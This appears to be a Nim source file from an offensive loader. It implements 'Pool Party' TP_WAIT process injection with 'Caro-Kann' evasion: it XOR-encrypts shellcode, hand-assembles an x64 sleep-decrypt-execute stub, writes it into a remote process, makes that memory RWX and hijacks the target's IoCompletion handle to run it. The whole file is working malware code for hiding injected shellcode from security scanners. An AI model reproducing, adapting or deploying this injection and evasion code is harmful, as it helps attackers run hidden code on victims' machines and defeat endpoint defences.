#═══════════════════════════════════════════════════════════════
# CARO-KANN: Memory Scan Evasion
#═══════════════════════════════════════════════════════════════
# POOL PARTY TP_WAIT + CARO-KANN INTEGRATION
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_POOL_PARTY_WAIT and USE_CARO_KANN:
    # XOR encryption for shellcode
    proc xorEncryptPoolParty(data: seq[byte], key: uint32): seq[byte] =
      var encrypted = newSeq[byte](data.len)
      var keyBytes: array[4, byte]
      keyBytes[0] = byte((key shr 0) and 0xFF)
      keyBytes[1] = byte((key shr 8) and 0xFF)
      keyBytes[2] = byte((key shr 16) and 0xFF)
      keyBytes[3] = byte((key shr 24) and 0xFF)

      for i in 0 ..< data.len:
        encrypted[i] = data[i] xor keyBytes[i mod 4]

      return encrypted

    # Build Caro-Kann decryptor stub for Pool Party
    # This stub will be called by the TP_WAIT wrapper
    proc buildPoolPartyCaroKannStub(encryptedShellcode: seq[byte], xorKey: uint32, sleepMs: uint32): seq[byte] =
      # Stub structure:
      # 1. Sleep for CARO_SLEEP_MS (evasion)
      # 2. XOR decrypt shellcode in-place
      # 3. Jump to decrypted shellcode
      # 4. Infinite loop (CoE - required for TP_WAIT callbacks)

      const STUB_SIZE = 128  # Decryptor stub size
      var fullPayload = newSeq[byte](STUB_SIZE + encryptedShellcode.len)

      # x64 assembly stub:
      # sub rsp, 28h           ; Shadow space
      # mov rcx, <sleep_ms>    ; Sleep duration
      # call Sleep             ; Anti-memory scan delay
      # add rsp, 28h           ; Restore stack
      #
      # ; XOR decryption loop
      # mov rdi, <encrypted_addr>  ; Shellcode address
      # mov rcx, <shellcode_len>   ; Shellcode length
      # mov eax, <xor_key>         ; XOR key
      # xor_loop:
      #   xor byte [rdi], al
      #   ror eax, 8
      #   inc rdi
      #   dec rcx
      #   jnz xor_loop
      #
      # call <shellcode_addr>  ; Execute decrypted shellcode
      # jmp $                  ; Infinite loop (CoE)

      var stub = newSeq[byte](STUB_SIZE)
      var pos = 0

      # sub rsp, 28h
      stub[pos] = 0x48'u8; pos += 1
      stub[pos] = 0x83'u8; pos += 1
      stub[pos] = 0xEC'u8; pos += 1
      stub[pos] = 0x28'u8; pos += 1

      # mov rcx, <sleep_ms> (mov rcx, imm32)
      stub[pos] = 0x48'u8; pos += 1
      stub[pos] = 0xC7'u8; pos += 1
      stub[pos] = 0xC1'u8; pos += 1
      stub[pos] = byte((sleepMs shr 0) and 0xFF); pos += 1
      stub[pos] = byte((sleepMs shr 8) and 0xFF); pos += 1
      stub[pos] = byte((sleepMs shr 16) and 0xFF); pos += 1
      stub[pos] = byte((sleepMs shr 24) and 0xFF); pos += 1

      # call Sleep (will be patched at runtime with Sleep address)
      # mov rax, <Sleep_addr>
      stub[pos] = 0x48'u8; pos += 1
      stub[pos] = 0xB8'u8; pos += 1
      # Placeholder for Sleep address (8 bytes) - "EGG1"
      stub[pos] = 0x11'u8; pos += 1  # EGG1 marker
      stub[pos] = 0x11'u8; pos += 1
      stub[pos] = 0x11'u8; pos += 1
      stub[pos] = 0x11'u8; pos += 1
      stub[pos] = 0x11'u8; pos += 1
      stub[pos] = 0x11'u8; pos += 1
      stub[pos] = 0x11'u8; pos += 1
      stub[pos] = 0x11'u8; pos += 1
      # call rax
      stub[pos] = 0xFF'u8; pos += 1
      stub[pos] = 0xD0'u8; pos += 1

      # add rsp, 28h
      stub[pos] = 0x48'u8; pos += 1
      stub[pos] = 0x83'u8; pos += 1
      stub[pos] = 0xC4'u8; pos += 1
      stub[pos] = 0x28'u8; pos += 1

      # mov rdi, <encrypted_shellcode_addr> (will be patched at runtime)
      stub[pos] = 0x48'u8; pos += 1
      stub[pos] = 0xBF'u8; pos += 1
      # Placeholder for encrypted shellcode address (8 bytes) - "EGG2"
      stub[pos] = 0x22'u8; pos += 1  # EGG2 marker
      stub[pos] = 0x22'u8; pos += 1
      stub[pos] = 0x22'u8; pos += 1
      stub[pos] = 0x22'u8; pos += 1
      stub[pos] = 0x22'u8; pos += 1
      stub[pos] = 0x22'u8; pos += 1
      stub[pos] = 0x22'u8; pos += 1
      stub[pos] = 0x22'u8; pos += 1

      # mov rcx, <shellcode_len>
      stub[pos] = 0x48'u8; pos += 1
      stub[pos] = 0xC7'u8; pos += 1
      stub[pos] = 0xC1'u8; pos += 1
      let shellcodeLen = cast[uint32](encryptedShellcode.len)
      stub[pos] = byte((shellcodeLen shr 0) and 0xFF); pos += 1
      stub[pos] = byte((shellcodeLen shr 8) and 0xFF); pos += 1
      stub[pos] = byte((shellcodeLen shr 16) and 0xFF); pos += 1
      stub[pos] = byte((shellcodeLen shr 24) and 0xFF); pos += 1

      # mov eax, <xor_key>
      stub[pos] = 0xB8'u8; pos += 1
      stub[pos] = byte((xorKey shr 0) and 0xFF); pos += 1
      stub[pos] = byte((xorKey shr 8) and 0xFF); pos += 1
      stub[pos] = byte((xorKey shr 16) and 0xFF); pos += 1
      stub[pos] = byte((xorKey shr 24) and 0xFF); pos += 1

      # xor_loop:
      # xor byte [rdi], al
      stub[pos] = 0x30'u8; pos += 1
      stub[pos] = 0x07'u8; pos += 1
      # ror eax, 8
      stub[pos] = 0xC1'u8; pos += 1
      stub[pos] = 0xC8'u8; pos += 1
      stub[pos] = 0x08'u8; pos += 1
      # inc rdi
      stub[pos] = 0x48'u8; pos += 1
      stub[pos] = 0xFF'u8; pos += 1
      stub[pos] = 0xC7'u8; pos += 1
      # dec rcx
      stub[pos] = 0x48'u8; pos += 1
      stub[pos] = 0xFF'u8; pos += 1
      stub[pos] = 0xC9'u8; pos += 1
      # jnz xor_loop (relative jump back)
      stub[pos] = 0x75'u8; pos += 1
      stub[pos] = 0xF3'u8; pos += 1  # Jump back 13 bytes

      # mov rax, <decrypted_shellcode_addr> (will be patched at runtime)
      stub[pos] = 0x48'u8; pos += 1
      stub[pos] = 0xB8'u8; pos += 1
      # Placeholder for decrypted shellcode address (8 bytes) - "EGG3"
      stub[pos] = 0x33'u8; pos += 1  # EGG3 marker
      stub[pos] = 0x33'u8; pos += 1
      stub[pos] = 0x33'u8; pos += 1
      stub[pos] = 0x33'u8; pos += 1
      stub[pos] = 0x33'u8; pos += 1
      stub[pos] = 0x33'u8; pos += 1
      stub[pos] = 0x33'u8; pos += 1
      stub[pos] = 0x33'u8; pos += 1
      # call rax
      stub[pos] = 0xFF'u8; pos += 1
      stub[pos] = 0xD0'u8; pos += 1

      # jmp $ (infinite loop - CoE required for TP_WAIT)
      stub[pos] = 0xEB'u8; pos += 1
      stub[pos] = 0xFE'u8; pos += 1

      # Copy stub to full payload
      for i in 0 ..< STUB_SIZE:
        fullPayload[i] = stub[i]

      # Append encrypted shellcode after stub
      for i in 0 ..< encryptedShellcode.len:
        fullPayload[STUB_SIZE + i] = encryptedShellcode[i]

      return fullPayload

    # Main Pool Party + Caro-Kann injection function
    proc poolPartyCaroKannRemote*(tProcess: HANDLE, shellcode: seq[byte], xorKey: uint32, sleepMs: uint32): bool =
      when defined(debugPoolParty):
        echo "[*] Pool Party + Caro-Kann mode"
        echo &"[*] XOR key: 0x{xorKey:08X}"
        echo &"[*] Sleep: {sleepMs}ms"

      # Step 1: XOR encrypt the shellcode
      let encryptedShellcode = xorEncryptPoolParty(shellcode, xorKey)
      when defined(debugPoolParty):
        echo &"[*] Encrypted shellcode: {encryptedShellcode.len} bytes"

      # Step 2: Build Caro-Kann decryptor stub + encrypted shellcode
      let fullPayload = buildPoolPartyCaroKannStub(encryptedShellcode, xorKey, sleepMs)
      when defined(debugPoolParty):
        echo &"[*] Full payload (stub + encrypted): {fullPayload.len} bytes"

      # Step 3: Allocate RW memory for stub + encrypted shellcode in remote process
      var remotePayloadAddr: PVOID = VirtualAllocEx(tProcess, NULL, fullPayload.len, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
      if remotePayloadAddr == nil:
        when defined(debugPoolParty):
          echo &"[!] VirtualAllocEx failed: {GetLastError()}"
        return false

      when defined(debugPoolParty):
        echo &"[*] Remote payload address: 0x{cast[uint64](remotePayloadAddr):016X}"

      # Step 4: Patch stub eggs with runtime addresses
      var patchedPayload = fullPayload

      # Patch EGG1: Sleep address
      when defined(iatHashing):
        let sleepAddr = cast[uint64](getSleep())
      else:
        let sleepAddr = cast[uint64](GetProcAddress(GetModuleHandleA("kernel32.dll"), "Sleep"))
      for i in 0 ..< patchedPayload.len - 7:
        if patchedPayload[i] == 0x11'u8 and patchedPayload[i+1] == 0x11'u8 and
           patchedPayload[i+2] == 0x11'u8 and patchedPayload[i+3] == 0x11'u8:
          patchedPayload[i+0] = byte((sleepAddr shr 0) and 0xFF)
          patchedPayload[i+1] = byte((sleepAddr shr 8) and 0xFF)
          patchedPayload[i+2] = byte((sleepAddr shr 16) and 0xFF)
          patchedPayload[i+3] = byte((sleepAddr shr 24) and 0xFF)
          patchedPayload[i+4] = byte((sleepAddr shr 32) and 0xFF)
          patchedPayload[i+5] = byte((sleepAddr shr 40) and 0xFF)
          patchedPayload[i+6] = byte((sleepAddr shr 48) and 0xFF)
          patchedPayload[i+7] = byte((sleepAddr shr 56) and 0xFF)
          break

      # Patch EGG2: Encrypted shellcode address (stub base + STUB_SIZE)
      let encryptedAddr = cast[uint64](remotePayloadAddr) + 128  # STUB_SIZE
      for i in 0 ..< patchedPayload.len - 7:
        if patchedPayload[i] == 0x22'u8 and patchedPayload[i+1] == 0x22'u8 and
           patchedPayload[i+2] == 0x22'u8 and patchedPayload[i+3] == 0x22'u8:
          patchedPayload[i+0] = byte((encryptedAddr shr 0) and 0xFF)
          patchedPayload[i+1] = byte((encryptedAddr shr 8) and 0xFF)
          patchedPayload[i+2] = byte((encryptedAddr shr 16) and 0xFF)
          patchedPayload[i+3] = byte((encryptedAddr shr 24) and 0xFF)
          patchedPayload[i+4] = byte((encryptedAddr shr 32) and 0xFF)
          patchedPayload[i+5] = byte((encryptedAddr shr 40) and 0xFF)
          patchedPayload[i+6] = byte((encryptedAddr shr 48) and 0xFF)
          patchedPayload[i+7] = byte((encryptedAddr shr 56) and 0xFF)
          break

      # Patch EGG3: Decrypted shellcode address (same as encrypted - decrypt in-place)
      for i in 0 ..< patchedPayload.len - 7:
        if patchedPayload[i] == 0x33'u8 and patchedPayload[i+1] == 0x33'u8 and
           patchedPayload[i+2] == 0x33'u8 and patchedPayload[i+3] == 0x33'u8:
          patchedPayload[i+0] = byte((encryptedAddr shr 0) and 0xFF)
          patchedPayload[i+1] = byte((encryptedAddr shr 8) and 0xFF)
          patchedPayload[i+2] = byte((encryptedAddr shr 16) and 0xFF)
          patchedPayload[i+3] = byte((encryptedAddr shr 24) and 0xFF)
          patchedPayload[i+4] = byte((encryptedAddr shr 32) and 0xFF)
          patchedPayload[i+5] = byte((encryptedAddr shr 40) and 0xFF)
          patchedPayload[i+6] = byte((encryptedAddr shr 48) and 0xFF)
          patchedPayload[i+7] = byte((encryptedAddr shr 56) and 0xFF)
          break

      # Step 5: Write patched payload to remote process
      if WriteProcessMemory(tProcess, remotePayloadAddr, addr patchedPayload[0], patchedPayload.len, NULL) == 0:
        when defined(debugPoolParty):
          echo &"[!] WriteProcessMemory failed: {GetLastError()}"
        return false

      # Step 6: Change memory to RWX (encrypted shellcode will be decrypted in-place)
      var oldProtect: DWORD
      if VirtualProtectEx(tProcess, remotePayloadAddr, fullPayload.len, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
        when defined(debugPoolParty):
          echo &"[!] VirtualProtectEx failed: {GetLastError()}"
        return false

      when defined(debugPoolParty):
        echo "[+] Caro-Kann payload written and protected"

      # Step 7: Hijack IoCompletion handle
      let hIoCompletion = hijackProcessIoPort(tProcess)
      if hIoCompletion == cast[HANDLE](-1):
        when defined(debugPoolParty):
          echo "[!] Failed to hijack IoCompletion handle"
        return false

      when defined(debugPoolParty):
        echo &"[+] Hijacked IoCompletion handle: 0x{hIoCompletion.toHex()}"

      # Step 8: Perform TP_WAIT injection (callback points to Caro-Kann stub!)
      if not poolPartyWaitRemote(tProcess, remotePayloadAddr, hIoCompletion):
        when defined(debugPoolParty):
          echo "[!] Pool Party TP_WAIT injection failed"
        return false

      return true
